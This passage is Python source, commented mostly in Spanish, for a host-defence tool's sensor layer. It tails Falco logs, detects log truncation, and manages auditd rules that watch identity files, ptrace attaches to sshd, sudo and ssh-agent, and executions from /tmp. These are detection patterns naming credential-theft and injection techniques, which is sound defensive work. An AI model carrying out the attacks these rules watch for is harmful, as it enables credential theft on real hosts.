"""Arx · sensors — capa de sensores del sistema con degradación.

Detecta y usa lo que haya en el host, con fallback a los colectores base de `recon`:
  · osquery   — consultas SQL al estado del sistema (multiplataforma).
  · auditd    — eventos de syscalls/ficheros (Linux) con reglas PROPIAS de Arx (claves
                arx_ident / arx_canary / arx_denied), leídos de forma incremental del propio log.
  · Falco     — comportamiento en kernel/eBPF (Linux); su JSONL se lee por offset.

INCREMENTAL: cada barrido entrega solo los eventos nuevos desde el anterior. El primer
barrido fija el punto de partida y no re-emite la historia (evita la inundación inicial).

Todo degrada: si un sensor no está, su colector devuelve [] y `guard` sigue con la
detección por anomalía de la baseline.
"""
from __future__ import annotations

import collections
import contextlib
import errno
import glob
import hashlib
import ipaddress
import json
import os
import re
import stat
import subprocess
import sys
import time
from pathlib import Path

from arx import config, memo, redact, runcmd
from arx.i18n import tr
from arx.modules import authaudit, authlogs, nftnl, recon, sameinode, setid, statsig, vitals
from arx.textio import textlines, textread
from arx.statelock import serialized
from arx.modules import treeops

FALCO_LOG = "/var/log/falco/events.json"
MAX_EVENTS = 20  # por sensor y barrido: una avalancha se resume, no se vuelca entera

_FALCO_SEV = {
    "Emergency": "crit", "Alert": "crit", "Critical": "crit", "Error": "high",
    "Warning": "med", "Notice": "low", "Informational": "info", "Debug": "info",
}

# Ficheros de identidad vigilados por auditd (escritura/atributos).
IDENT_WATCH = ["/etc/passwd", "/etc/shadow", "/etc/group", "/etc/sudoers", "/etc/sudoers.d",
               "/root/.ssh"]
# B77: quién escribe la configuración crítica (solo autoría: estos eventos no son hallazgos por sí mismos)
CFG_KEY = "arx_cfg"
CFG_WATCH = ["/etc/apt", "/etc/yum.repos.d", "/etc/dnf", "/etc/pki/rpm-gpg",   # W9: la cadena de confianza de dnf
             "/etc/distro.repos.d", "/usr/share/dnf5",
             "/etc/systemd/system", "/usr/local/lib/systemd", "/etc/crontab", "/etc/cron.d",
             "/etc/cron.hourly", "/etc/cron.daily", "/etc/cron.weekly", "/etc/cron.monthly", "/var/spool/cron",
             # persistencias fuera de systemd y cron; en /root, ficheros sueltos (no el historial de la shell)
             "/etc/rc.local", "/etc/profile", "/etc/profile.d", "/etc/bash.bashrc", "/etc/environment",
             "/etc/ld.so.conf", "/etc/ld.so.conf.d", "/root/.bashrc", "/root/.profile", "/root/.bash_profile",
             # 0.1.2 · cobertura-red (revisión O5): los grupos nuevos, para que lo que escribe dpkg se adopte
             "/etc/logrotate.conf", "/etc/logrotate.d", "/etc/default/grub", "/etc/default/grub.d", "/etc/grub.d",
             "/etc/kernel/cmdline", "/etc/polkit-1/rules.d", "/etc/NetworkManager/dispatcher.d", "/etc/dhcp",
             "/etc/network", "/etc/ppp", "/etc/networkd-dispatcher", "/etc/security/pam_env.conf",
             "/etc/environment.d", "/etc/ssh/sshrc", "/etc/gitconfig", "/etc/fstab",
             # 0.1.3 (F2): who wrote these too, for the per-account action log
             "/etc/ld.so.preload", "/etc/pam.d", "/etc/ssh/sshd_config", "/etc/ssh/sshd_config.d",
             "/etc/sudo.conf", "/usr/local/bin", "/usr/local/sbin",
             "/usr/local/share/ca-certificates", "/etc/pki/ca-trust/source", "/etc/ca-certificates/trust-source"]
# 0.1.3 (F2): who ran the package manager. dpkg and apt open its lock for writing once per run; the record carries
# the loginuid and session the kernel gave at login (inherited through sudo), so a package log line is attributed
# to the run that held the lock when it was written
PKG_KEY = "arx_pkg"
PKG_LOCKS = ("/var/lib/dpkg/lock",)
# 0.1.3 (F2): a program run from where anyone can drop one, by a login session: the kernel's record of the exec (its
# identity and the exact file), however briefly it ran
EXEC_KEY = "arx_exec"
EXEC_DIRS = ("/tmp", "/var/tmp", "/dev/shm")
WRITERS_STATE = "cfg-writers.json"
WRITERS_PER_PATH = 8
WRITERS_PATHS = 2000
WRITERS_TTL_S = 30 * 86400


def available() -> dict:
    return {
        "osquery": bool(runcmd.tool("osqueryi")),
        "auditd": bool(runcmd.tool("ausearch") and runcmd.tool("auditctl")),
        "falco": bool(runcmd.tool("falco")) or Path(FALCO_LOG).exists(),
    }


def audit_status() -> str | None:
    """«ok», «no-daemon» (el núcleo contesta pero no hay daemon registrado: pid 0, aún no arrancó o está parado),
    «off» (el núcleo contesta con la auditoría apagada: enabled 0, p. ej. tras un arranque en el que auditd no
    arrancó), «unreachable» (el núcleo no deja: un LXC sin privilegios) o None si no se puede saber."""
    if not (runcmd.tool("auditctl") and runcmd.tool("ausearch")):
        return "unreachable"
    if not _is_root():
        return None
    try:
        r = runcmd.run(["auditctl", "-s"], capture_output=True, text=True, timeout=10,
                           env={"LC_ALL": "C", "LANG": "C"})
    except (OSError, subprocess.TimeoutExpired):
        return None
    if r.returncode != 0:
        return "unreachable"
    if re.search(r"^enabled 0$", r.stdout, re.M):
        # rev auditreglas: apagada no es inalcanzable. Tras un arranque en el que auditd no arrancó (sus reglas no
        # cargaron) el núcleo dice enabled 0: darlo por un contenedor apagaba la vigilancia que lo dice y lo repone
        return "off"
    # laboratorio de campo, LXC: la auditoría del host contestaba «enabled 1 … pid 0»: sin daemon, ni un evento
    return "no-daemon" if re.search(r"^pid 0$", r.stdout, re.M) else "ok"


def audit_watch_applies(status: str | None) -> bool:
    """¿Vigila el guardián auditd y sus reglas con este estado al arrancar? Solo no, si el núcleo no deja (un LXC sin
    privilegios). Sin daemon todavía o con la auditoría apagada (tras un arranque fallido), sí: lo dice y lo repone."""
    return status != "unreachable"


def audit_working() -> bool | None:
    """¿Llega auditd al subsistema de auditoría del núcleo, con su daemon? Instalado no basta: en un LXC sin privilegios
    `auditctl -s` falla, o contesta sin daemon. None si no se puede saber (sin root)."""
    st = audit_status()
    return None if st is None else st == "ok"


def osquery(sql: str, timeout: int = 10) -> list[dict] | None:
    if not runcmd.tool("osqueryi"):
        return None
    out = recon._run(["osqueryi", "--json", sql], timeout=timeout)
    if out is None:
        return None
    try:
        return json.loads(out)
    except ValueError:
        return None


# ── Falco (JSONL por offset) ─────────────────────────────────────────────────
def _cursor_path():
    return config.state_dir() / "sensor_cursors.json"


TAIL_PROOF = 256   # bytes del final de lo leído que se recuerdan (su sha256) para reconocer una rotación legítima


def _tail_proof(f, off: int) -> tuple[str | None, int]:
    """(sha256, longitud) de los bytes justo antes de `off`: lo que una copia rotada tiene que tener en el mismo sitio."""
    n = min(TAIL_PROOF, off)
    if n <= 0:
        return None, 0
    try:
        f.seek(off - n)
        return hashlib.sha256(f.read(n)).hexdigest(), n
    except OSError:
        return None, 0


def _rotated_copy(path: str, off: int, proof: str | None, n: int, since: float | None = None) -> str | None:
    """Revisión 0.1.2, 07-#10: logrotate con `copytruncate` copia el log a su rotado y lo VACÍA en su sitio (mismo
    inodo, tamaño menor): eso salía como `log_tamper` alto en cada rotación de auth.log. Es legítimo si una copia
    rotada (auth.log.1, auth.log-AAAAMMDD, también comprimida) tiene, en el mismo sitio, los mismos bytes que se
    leyeron por última vez: la rotación conservó lo que había. Vaciarlo sin dejar copia (o dejando otra cosa) sigue
    siendo borrar huellas.

    Revisión G3: una copia .gz se leía ENTERA en memoria hasta `off` (un auth.log de 300 MB: de 31 a 359 MB de memoria
    residente, con MemoryMax=512M). Ahora se busca con `seek` (descomprime por trozos, sin juntarlo) y se leen solo los
    `n` bytes; y solo se miran las copias de después de la última lectura (`since`): una más vieja no puede tenerlos."""
    if not proof or n <= 0:
        return None
    import gzip
    cands = []
    for c in set(glob.glob(path + ".1") + glob.glob(path + ".1.gz") + glob.glob(path + "-[0-9]*")):
        try:
            mt = os.path.getmtime(c)
        except OSError:
            continue
        if since is None or mt >= since - 3600:   # con margen: logrotate puede conservar la fecha del original
            cands.append((mt, c))
    for _mt, cand in sorted(cands, reverse=True)[:6]:
        try:
            if cand.endswith(".gz"):
                with gzip.open(cand, "rb") as g:
                    g.seek(off - n)
                    chunk = g.read(n)
            else:
                with open(cand, "rb") as g:
                    if os.fstat(g.fileno()).st_size < off:
                        continue
                    g.seek(off - n)
                    chunk = g.read(n)
        except (OSError, EOFError, ValueError):
            continue
        if len(chunk) == n and hashlib.sha256(chunk).hexdigest() == proof:
            return cand
    return None


@serialized("sensors_cursor", soft=True)
def _tail_new(path: str, name: str) -> tuple[list[str], bool]:
    """(Líneas añadidas a `path` desde la última lectura, hubo_truncado).

    Detecta rotación (cambio de inode: normal, logrotate) y TRUNCADO (mismo inode,
    tamaño menor: alguien vació el log — anti-forense clásico, ver lab L9). Un truncado que
    deja su copia rotada con lo que ya se había leído es `copytruncate` de logrotate: no se avisa.
    El primer barrido arranca al final y no re-emite la historia.
    """
    cursors = config.read_json(_cursor_path())
    cur = cursors.get(name)
    try:
        st = os.stat(path)
    except OSError:
        return [], False
    if cur is None:  # primera vez: arrancar al final, no re-emitir la historia
        proof, n = None, 0
        try:
            with open(path, "rb") as f:
                proof, n = _tail_proof(f, st.st_size)
        except OSError:
            pass
        cursors[name] = {"ino": st.st_ino, "off": st.st_size, "tail": proof, "tail_n": n, "at": time.time()}
        config.write_json(_cursor_path(), cursors, soft=True)
        return [], False
    tampered = cur.get("ino") == st.st_ino and st.st_size < cur.get("off", 0)
    if tampered and _rotated_copy(path, int(cur.get("off") or 0), cur.get("tail"), int(cur.get("tail_n") or 0),
                                  since=cur.get("at")):
        tampered = False   # copytruncate: lo leído está en la copia rotada; lo nuevo empieza en 0
        cur = {**cur, "off": 0}
    off = cur.get("off", 0) if cur.get("ino") == st.st_ino and not tampered else 0
    try:
        with open(path, "rb") as f:
            f.seek(off)
            data = f.read(4 * 1024 * 1024)
            # no partir una línea a medias: avanzar solo hasta el último salto de línea completo
            cut = data.rfind(b"\n") + 1
            proof, n = _tail_proof(f, off + cut)
    except OSError:
        return [], False
    # «at»: cuándo se leyó algo nuevo por última vez (sin nada nuevo no cambia: el cursor no se reescribe en reposo)
    at = time.time() if cut or off != cur.get("off") or st.st_ino != cur.get("ino") else cur.get("at")
    cursors[name] = {"ino": st.st_ino, "off": off + cut, "tail": proof, "tail_n": n, "at": at}
    config.write_json(_cursor_path(), cursors, soft=True)
    return textlines(data[:cut].decode("utf-8", "replace")), tampered


def read_falco_events(path: str = FALCO_LOG) -> list[dict]:
    """Eventos Falco NUEVOS (requiere json_output=true en su config)."""
    events = []
    lines, _ = _tail_new(path, "falco")
    for line in lines[-MAX_EVENTS:]:
        try:
            e = json.loads(line)
        except ValueError:
            continue
        events.append(
            {
                "sev": _FALCO_SEV.get(e.get("priority", ""), "med"),
                "kind": "falco",
                "detail": f"Falco · {e.get('rule', '?')}: {e.get('output', '')}"[:400],
                "why": tr("Falco behavior rule fired"),
            }
        )
    return events


# ── auditd (reglas propias + checkpoint) ─────────────────────────────────────
def _is_root() -> bool:
    return hasattr(os, "geteuid") and os.geteuid() == 0


# B50: fanotify solo ve las aperturas que el kernel permite (la comprobación de permisos va antes del evento).
# Una regla de syscall de auditd sí registra el intento denegado sobre el propio fichero.
DENIED_KEY = "arx_denied"
# W3 (0.1.0): engancharse a otro proceso (PTRACE_ATTACH 0x10, PTRACE_SEIZE 0x4206) para leer o cambiar su memoria: así
# se roban contraseñas a sshd, sudo o un agente de claves, o se inyecta código en un servicio.
PTRACE_KEY = "arx_ptrace"
PTRACE_REQUESTS = ("0x10", "0x4206")
_PTRACE_SENSITIVE = re.compile(r"^(?:sshd|sshd-session|sshd-auth|sudo|su|ssh-agent|gpg-agent|passwd|login|"
                               r"systemd-logind|polkitd|python3(?:\.\d+)?|arx)$")
_PTRACE_DEBUGGERS = re.compile(r"^(?:gdb|strace|ltrace|perf|lldb|valgrind|py-spy|rr)$")
DENIED_SYSCALLS = ("openat", "open", "openat2")  # no todas existen en cada arquitectura: cada una se prueba
# W12 (0.1.0, medido con Atomic Red Team): un SUID o SGID nuevo, en el momento. El recorrido de todo el disco va cada
# hora (es caro): un binario SUID que vive menos que eso (soltarlo en /tmp, usarlo, borrarlo) no se veía. La regla solo
# salta si el modo que se pone lleva esos bits (`a1&0xc00`): un chmod normal ni se registra.
PRIVBIT_KEY = "arx_privbit"
_AUDIT_ID = re.compile(r"\bmsg=audit\((\d+\.\d+:\d+)\)")
DENIED_MAX_PATHS = 64


def _audit_arch() -> str:
    import sys
    return "b64" if sys.maxsize > 2 ** 32 else "b32"


def ensure_audit_rules(canary_paths: list[str] | None = None) -> bool:
    """Instala (idempotente) las reglas de Arx en auditd. Requiere root + auditctl."""
    if not (_is_root() and runcmd.tool("auditctl")):
        return False
    _load_audit_rules(canary_paths)
    return True


def _load_audit_rules(canary_paths: list[str] | None = None) -> int:
    """G-N6 (0.1.2): _install_audit_rules anotando si no se pudo (auditctl colgado o que falla). Antes, si fallaba al
    arrancar y auditctl seguía colgado, el intento solo se repetía cada AUDIT_RULES_CHECK_S y las vueltas de entre
    medias contaban como buenas: nadie avisaba de que auditd no tenía las reglas de Arx."""
    try:
        added = _install_audit_rules(canary_paths)
    except (OSError, subprocess.SubprocessError) as e:
        lf = _audit_watch.get("load_failed") or {"since": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
                                                 "reported": False}
        lf["error"] = f"{type(e).__name__}: {e}"[:160]
        _audit_watch["load_failed"] = lf
        raise
    _audit_watch.pop("load_failed", None)
    return added


def _rules_missing_finding() -> list[dict]:
    """Una vez por episodio: las reglas de Arx no se pudieron cargar."""
    lf = _audit_watch.get("load_failed")
    if not lf or lf.get("reported") or _audit_watch.get("disabled"):
        return []
    lf["reported"] = True
    return [{"sev": "high", "kind": "audit_rules_missing", "fp_key": f"audit_rules_missing|{lf['since']}",
             "detail": tr("Arx's audit rules could not be loaded ({error}): Arx retries every {m} min, and once they load "
                          "it also sees writes to identity files, canaries, denied reads and who wrote what",
                          error=lf.get("error") or "?", m=AUDIT_RULES_CHECK_S // 60),
             "why": tr("auditctl hanging or failing leaves auditd without Arx's rules while everything else looks "
                       "fine")}]


def _wanted_rules(canary_paths: list[str] | None = None) -> list[list[str]]:
    """Las reglas de Arx (lo que va detrás de `auditctl`), solo de rutas que existen ahora."""
    rules: list[list[str]] = []
    watches = [(p, "wa", "arx_ident") for p in IDENT_WATCH if os.path.exists(p)]
    watches += [(p, "wa", CFG_KEY) for p in CFG_WATCH + glob.glob("/home/*/.ssh") if os.path.exists(p)]
    watches += [(p, "rwa", "arx_canary") for p in (canary_paths or []) if os.path.exists(p)]
    watches += [(p, "w", PKG_KEY) for p in PKG_LOCKS if os.path.exists(p)]   # 0.1.3 (F2)
    try:   # 0.1.2 · canarios (R5): la llave de los cebos con eco; su lectura por otro que Arx avisa (y la rota)
        from arx.modules import canaryecho
        watches += [(p, "rwa", CANARYKEY_KEY) for p in canaryecho.key_paths() if os.path.exists(p)]
    except Exception as _err:  # noqa: BLE001
        vitals.swallowed("sensors._wanted_rules", _err)
        pass
    rules += [["-w", path, "-p", perm, "-k", key] for path, perm, key in watches]
    for arch in sorted({_audit_arch(), "b32"}):  # una llamada de 32 bits en un host de 64 no pasa por la regla b64
        rules += [["-a", "always,exit", "-F", f"arch={arch}", "-S", "ptrace", "-F", f"a0={req}", "-k", PTRACE_KEY]
                  for req in PTRACE_REQUESTS]
        rules += setid.rules(arch, PRIVBIT_KEY)
        from arx.modules import kcover   # 0.1.2 · cobertura-kernel: process_vm_readv/writev y CLONE_NEWUSER
        rules += kcover.audit_rules(arch)
        rules += [["-a", "always,exit", "-F", f"arch={arch}", "-S", sc, "-F", f"dir={d}", "-F", "auid!=4294967295",
                   "-k", EXEC_KEY] for sc in ("execve", "execveat") for d in EXEC_DIRS if os.path.isdir(d)]
    from arx.modules import filewatch  # perezoso: los mismos ficheros que vigila fanotify
    for path in filewatch.sensitive_files()[:DENIED_MAX_PATHS]:
        rules += [["-a", "always,exit", "-F", f"arch={_audit_arch()}", "-S", syscall, "-F", f"path={path}",
                   "-F", "success=0", "-k", DENIED_KEY] for syscall in DENIED_SYSCALLS]
    # rev auditreglas (1): solo lo que carga en ESTA máquina (`open` no existe en arm64; una carpeta que ya no está):
    # una regla que no carga hace fallar audit-rules.service en el arranque, y con audit 4 auditd no arranca. Lo que se
    # queda fuera, con su porqué, lo dice doctor
    from arx.modules import auditrules
    out, dropped = [], {}
    for r in rules:
        p = auditrules.rule_problem(r)
        if p is None:
            out.append(r)
        else:
            dropped[" ".join(r)] = p
    _audit_watch["dropped"] = dropped
    return out


def dropped_rules() -> dict:
    """{regla: problema} de las reglas que Arx quería y no carga en esta máquina (no se escriben ni se cargan)."""
    return dict(_audit_watch.get("dropped") or {})


def _rule_present(rule: list[str], current: str) -> bool:
    """¿Está ya cargada? (por lo que dice `auditctl -l`, que escribe las reglas a su manera)."""
    if rule[0] == "-w":
        return f"-w {rule[1]} " in current and f"-k {rule[5]}" in current
    key = rule[-1]
    fields = [v for k, v in zip(rule, rule[1:]) if k == "-F"]
    if key == PTRACE_KEY:
        arch = next(v for v in fields if v.startswith("arch="))
        req = next(v for v in fields if v.startswith("a0="))
        return f"-S ptrace -F {req} " in f"{current} " and f"key={PTRACE_KEY}" in current and arch in current
    if key in ("arx_procmem", "arx_userns"):   # 0.1.2 · cobertura-kernel: la llamada, la clave y la arquitectura
        from arx.modules import kcover
        return kcover.rule_present(rule, current)
    if key == EXEC_KEY:   # 0.1.3 (F2): the call, the folder, the key and the architecture
        arch = next(v for v in fields if v.startswith("arch="))
        sc = rule[rule.index("-S") + 1]
        d = next(v for v in fields if v.startswith("dir="))
        return any(f"-S {sc} " in f"{line} " and f"{d} " in f"{line} " and f"key={EXEC_KEY}" in line and arch in line
                   for line in textlines(current))
    if key == PRIVBIT_KEY:   # auditctl -l reescribe la máscara a su manera: basta la llamada, la clave y la arquitectura
        arch = next(v for v in fields if v.startswith("arch="))
        sc = rule[rule.index("-S") + 1]
        return any(f"-S {sc} " in f"{line} " and f"key={PRIVBIT_KEY}" in line and arch in line
                   for line in textlines(current))
    path = next((v for v in fields if v.startswith("path=")), None)
    if key == DENIED_KEY:   # rev auditreglas: la regla entera (su llamada y su arquitectura): no basta otra con la ruta
        arch = next((v for v in fields if v.startswith("arch=")), "")
        sc = rule[rule.index("-S") + 1]
        return any(f"-S {sc} " in f"{line} " and f"{path} " in f"{line} " and f"key={key}" in line and arch in line
                   for line in textlines(current))
    return any(f"{path} " in f"{line} " and f"key={key}" in line for line in textlines(current))


def _install_audit_rules(canary_paths: list[str] | None = None) -> int:
    """Las reglas de Arx que FALTABAN y se volvieron a poner (por el código de salida de auditctl: una que ya está da
    error, así que un formato de `auditctl -l` distinto no cuenta como «faltaba»). Una regla que se pone por primera
    vez (una ruta vigilada que acaba de aparecer: el ~/.ssh de una cuenta nueva) no faltaba: no cuenta; tampoco la de una
    carpeta que se borró y ha vuelto (un paquete purgado, una cuenta): su regla se fue con ella. Si el fichero
    persistente de Arx existe, queda al día con lo que se cargó."""
    current = recon._run(["auditctl", "-l"])
    if current is None:   # G-N6: sin respuesta (colgado o fallando): no se intenta regla a regla (10 s cada una)
        raise OSError(errno.EIO, "auditctl -l did not answer")
    readded = loaded_now = 0
    wanted = _wanted_rules(canary_paths)
    from arx.modules import auditwake
    folders = auditwake.take_folders_gone()
    now_wanted = {" ".join(r) for r in wanted if not (r[0] == "-w" and r[1] in folders)}
    loaded: set = _audit_watch.setdefault("loaded", set())
    loaded &= now_wanted
    # Lo que este sistema no puede cargar (en aarch64 no hay `chmod` de 64 bits; el auditctl de Rocky 9 no conoce
    # fchmodat2) no se reintenta en cada comprobación: eran tres procesos más por minuto, más otro `auditctl -l` y un
    # `auditctl -s` (rc3 en Rocky 9: 0,70 % de CPU en reposo). Otra vez al cabo de una hora o si auditd se reinicia.
    bad: dict = _audit_watch.setdefault("unloadable", {})
    mono = time.monotonic()
    from arx.modules import kcover   # 0.1.2 · cobertura-kernel (O11): lo que ya ve el núcleo sale de auditd
    for arch in sorted({_audit_arch(), "b32"}):
        for rule in kcover.retired_rules(arch):
            if _rule_present(rule, current):
                runcmd.run(["auditctl", "-d", *rule[1:]], capture_output=True, text=True, timeout=10)
    for rule in wanted:
        ident = " ".join(rule)
        if _rule_present(rule, current):
            loaded.add(ident)
            bad.pop(ident, None)
            continue
        if ident in bad and mono - bad[ident][0] < UNLOADABLE_RETRY_S:
            continue
        r = runcmd.run(["auditctl", *rule], capture_output=True, text=True, timeout=10)
        if r.returncode == 0:
            readded += ident in loaded
            loaded_now += 1
            loaded.add(ident)
            bad.pop(ident, None)
        else:   # desconocida aquí; o ya estaba con otro formato de `auditctl -l`; o reglas inmutables (-e 2)
            bad[ident] = (mono, "unknown" in str(getattr(r, "stderr", "") or "").lower())
    added = readded
    # al fichero persistente no va lo que este sistema no conoce; con reglas inmutables sí va lo demás: entra al arrancar
    wanted = [r for r in wanted if not bad.get(" ".join(r), (0, False))[1]]
    tried = loaded_now
    try:  # sin nada nuevo, lo cargado es lo de antes: no hace falta otro `auditctl -l`
        persist_audit_rules(canary_paths, current=None if tried else current, wanted=wanted)
    except Exception as _err:  # noqa: BLE001 - el fichero persistente es un extra: nunca tumba la carga en caliente
        vitals.swallowed("sensors._install_audit_rules", _err)
        pass
    return added


# W9: las reglas también en /etc/audit/rules.d. auditd las carga en cada arranque y al reiniciarse: sin ellas, cada
# reinicio de auditd dejaba a Arx sin autoría hasta su comprobación siguiente, y con las reglas inmutables (`-e 2`,
# perfiles STIG/CIS de RHEL) no entraban nunca: auditctl rechaza cualquier cambio hasta reiniciar. Lo escribe
# `arx service install` (y la actualización); el guardián lo mantiene al día; se va con `arx service uninstall`.
AUDIT_RULES_D = "/etc/audit/rules.d"
ARX_AUDIT_RULES = f"{AUDIT_RULES_D}/50-arx.rules"
_ARX_RULES_HEADER = (
    "## Arx: its audit rules, so that they load at boot and when auditd restarts (arx service install).\n"
    "## Arx rewrites this file; it goes away with arx service uninstall.\n"
    "## Each rule is checked against this machine before it is written (its system calls for its architecture, the\n"
    "## folder of its path), and again while Arx runs. -c keeps loading the rules that follow if one still fails.\n"
    "-c\n")


def audit_immutable() -> bool:
    """¿Las reglas de auditoría están bloqueadas hasta reiniciar (`-e 2`)?"""
    out = recon._run(["auditctl", "-s"]) or ""
    return bool(re.search(r"^enabled 2\b", out, re.M))


def persist_audit_rules(canary_paths: list[str] | None = None, create: bool = False, current: str | None = None,
                        wanted: list[list[str]] | None = None) -> bool:
    """Escribe 50-arx.rules con las reglas de Arx que están cargadas (con las reglas inmutables, las que quiere: no
    se pueden probar hasta el arranque). Sin `create`, solo pone al día uno que ya existe. `current` es el listado de
    `auditctl -l` si ya se tiene. True si quedó escrito."""
    if not _is_root() or not os.path.isdir(AUDIT_RULES_D):
        return False
    if not create and not os.path.exists(ARX_AUDIT_RULES):
        return False
    rules = _wanted_rules(canary_paths) if wanted is None else wanted
    try:   # 0.1.2 · canarios (B4): las rutas de los cebos con eco van al núcleo, nunca al fichero de reglas de /etc
        from arx.modules import canaries
        private = canaries.private_paths()
        rules = [r for r in rules if not (len(r) > 1 and r[0] == "-w" and r[1] in private)]
    except Exception as _err:  # noqa: BLE001
        vitals.swallowed("sensors.persist_audit_rules", _err)
        pass
    if current is None:
        current = recon._run(["auditctl", "-l"]) or ""
    loaded = [r for r in rules if _rule_present(r, current)]
    # todas cargadas: esas; falta alguna: si las reglas están bloqueadas (-e 2) van las que se quieren (entran al
    # arrancar); si no, solo las cargadas (una que no carga no se escribe)
    rules = loaded if len(loaded) == len(rules) or not audit_immutable() else rules
    # una línea por regla, y (rev auditreglas, 1) solo las que cargan aquí: lo que lleve espacios o caracteres de
    # control partiría la línea, y una llamada o una carpeta que no existe haría fallar el arranque de auditd
    from arx.modules import auditrules
    lines = [" ".join(r) for r in rules if auditrules.rule_problem(r) is None]
    text = _ARX_RULES_HEADER + "".join(line + "\n" for line in lines)
    try:
        with open(ARX_AUDIT_RULES, encoding="utf-8", newline="\n") as f:
            if f.read() == text:
                return True
    except OSError:
        pass
    bad = auditrules.file_problems(ARX_AUDIT_RULES)
    if bad:   # rev auditreglas (3, 5): lo que había y no cargaba (de una versión anterior): para decir la causa al arrancar
        fix = {"boot": _boot_id(), "n": len(bad), "why": auditrules.problem_text(bad[0][2]), "rule": " ".join(bad[0][1])}
        _audit_watch["fixed_file"] = fix
        try:   # también para el guardián, si lo reescribe la instalación (otro proceso)
            _fix_state_update(fixed=fix)
        except OSError:
            pass
    from arx.modules import integrity
    try:
        integrity.place_own(ARX_AUDIT_RULES, text, 0o640)
    except OSError as e:
        config.say_unwritten(ARX_AUDIT_RULES, e)
        return False
    return True


def arx_audit_keys() -> set:
    """Las claves de las reglas de auditd de Arx: las suyas de siempre y las que lleve su fichero de reglas (una
    versión anterior pudo poner otras). Nunca una que no sea de Arx."""
    keys = set(AUDIT_KEYS) | {CANARYKEY_KEY}
    try:
        from arx.modules import landlock
        keys.add(landlock.TRIAL_KEY)
    except Exception as _err:  # noqa: BLE001
        vitals.swallowed("sensors.arx_audit_keys", _err)
    try:
        with open(ARX_AUDIT_RULES, encoding="utf-8", errors="replace", newline="\n") as f:
            text = f.read(1 << 20)
    except OSError:
        text = ""
    for line in text.split("\n"):
        words = line.split()
        for i, w in enumerate(words[:-1]):
            if w == "-k" and re.fullmatch(r"arx[_-][a-z0-9_-]{1,40}", words[i + 1]):
                keys.add(words[i + 1])
    return keys


def remove_loaded_rules() -> int:
    """Quita del núcleo las reglas de auditd de Arx (por cada clave suya, como `auditctl -D -k`); las de otros se
    quedan. Sin netlink de auditoría, con auditctl. Devuelve cuántas quitó (por netlink; con auditctl, cuántas claves)."""
    from arx.modules import auditnl
    keys = sorted(arx_audit_keys())
    rules = auditnl.list_rules()
    if rules is None:
        tool = runcmd.tool("auditctl")
        if not tool:
            return 0
        n = 0
        for k in keys:
            with contextlib.suppress(OSError, subprocess.TimeoutExpired):
                n += runcmd.run([tool, "-D", "-k", k], capture_output=True, check=False, timeout=15).returncode == 0
        return n
    return sum(auditnl.remove_key(k, rules) for k in keys)


BUILT_RULES_HEADER = "## This file is automatically generated from "   # la primera línea de lo que compone augenrules


def _without_arx_rules(text: str, keys: set) -> str:
    """Un fichero de reglas de auditd sin las de Arx (las que acaban en `-k` y una clave suya) ni el `-c` que las abre.
    Lo demás, tal cual."""
    out: list[str] = []
    for line in text.split("\n"):
        words = line.split()
        if len(words) > 2 and words[-2] == "-k" and words[-1] in keys:
            if out and out[-1].strip() == "-c":
                out.pop()
            continue
        out.append(line)
    return "\n".join(out)


def _built_rules(path: str) -> tuple[str, os.stat_result] | None:
    """El texto de un fichero que compuso augenrules, o None si no hay, no es un fichero normal o lo escribió otro."""
    try:
        st = os.lstat(path)
        if not stat.S_ISREG(st.st_mode) or st.st_size > 1 << 20:
            return None
        with open(path, encoding="utf-8", newline="\n") as f:
            text = f.read(1 << 20)
    except (OSError, ValueError):
        return None
    return (text, st) if text.startswith(BUILT_RULES_HEADER) else None


def _drop_arx_from_built_rules(keys: set) -> None:
    """augenrules compone audit.rules con lo de rules.d, y guarda la versión de antes en audit.rules.prev cuando cambia.
    Al irse Arx, sus reglas salen de los dos: así el próximo arranque de auditd tampoco deja una copia con ellas. La copia
    que sin las de Arx es igual que audit.rules sobra y se quita; la que tenga algo de otro se queda con ello."""
    from arx.modules import safepath
    rules_now = None
    for path in (AUDIT_RULES_LOADED, AUDIT_RULES_LOADED + ".prev"):
        built = _built_rules(path)
        if built is None:
            continue
        text, st = built
        rest = _without_arx_rules(text, keys)
        previous = path != AUDIT_RULES_LOADED
        if not previous:
            rules_now = rest
        if rest == text:
            continue
        try:
            if previous and rest == rules_now:
                os.unlink(path)
            else:
                safepath.put(path, rest, stat.S_IMODE(st.st_mode), (st.st_uid, st.st_gid))
        except OSError as e:
            config.say_unwritten(path, e)


def remove_audit_rules_file() -> None:
    """Quita 50-arx.rules, y las reglas de Arx de lo que augenrules compuso con él."""
    from arx.modules import integrity
    keys = arx_audit_keys()   # antes de borrarlo: también las claves que solo estén en él
    try:   # antes de borrar: su desaparición no es un aviso
        integrity.retire_own(ARX_AUDIT_RULES)
    except OSError:
        pass
    try:
        os.unlink(ARX_AUDIT_RULES)
    except OSError:
        pass
    _drop_arx_from_built_rules(keys)


# Reiniciar auditd (a mano, o al actualizarse su paquete) recarga sus reglas desde /etc/audit/rules.d y borra las que
# Arx puso con auditctl; `auditctl -D` las borra sin reiniciar nada. Piloto C: tras un stop/start de auditd, u24 y d13
# pasaron 11 h sin autoría, señuelos ni lecturas denegadas, sin un aviso (solo `arx doctor` lo veía). Ahora, en cada
# barrido, la identidad del daemon (pid + arranque, de /run/auditd.pid y /proc: sin procesos); si cambió, o cada
# AUDIT_RULES_CHECK_S, se reponen las reglas que falten y se avisa: medio si auditd se reinició, alto si siguió en
# marcha y las reglas desaparecieron, alto si auditd sigue parado dos comprobaciones seguidas.
AUDITD_PIDFILE = "/run/auditd.pid"
AUDIT_RULES_CHECK_S = 300    # el sondeo de reglas; un borrado (CONFIG_CHANGE op=remove_rule) lo adelanta al instante
AUDITD_ASK_S = 60            # preguntar al núcleo si auditd sigue (sin fichero de pid)
UNLOADABLE_RETRY_S = 3600
AUDITD_DOWN_CHECKS = 2
# `disabled`: el guardián vio al arrancar que auditd no llega al núcleo (un LXC sin privilegios): no aplica.
# `seen`: solo se avisa de que auditd está parado si este guardián lo vio en marcha (en un LXC nunca lo estuvo).
_audit_watch: dict = {"ident": None, "checked": None, "down_n": 0, "down_since": None, "seen": False,
                      "disabled": False, "kernel_at": None}


def _proc_start(pid: int, comm: str = "auditd") -> tuple | None:
    try:
        with open(f"/proc/{pid}/stat", newline="\n") as f:
            stat = f.read()
    except OSError:
        return None
    if stat[stat.find("(") + 1:stat.rfind(")")] != comm:
        return None
    try:
        return (pid, int(stat[stat.rfind(")") + 2:].split()[19]))
    except (IndexError, ValueError):
        return None


def _auditd_identity(ask_kernel: bool = True) -> tuple | None:
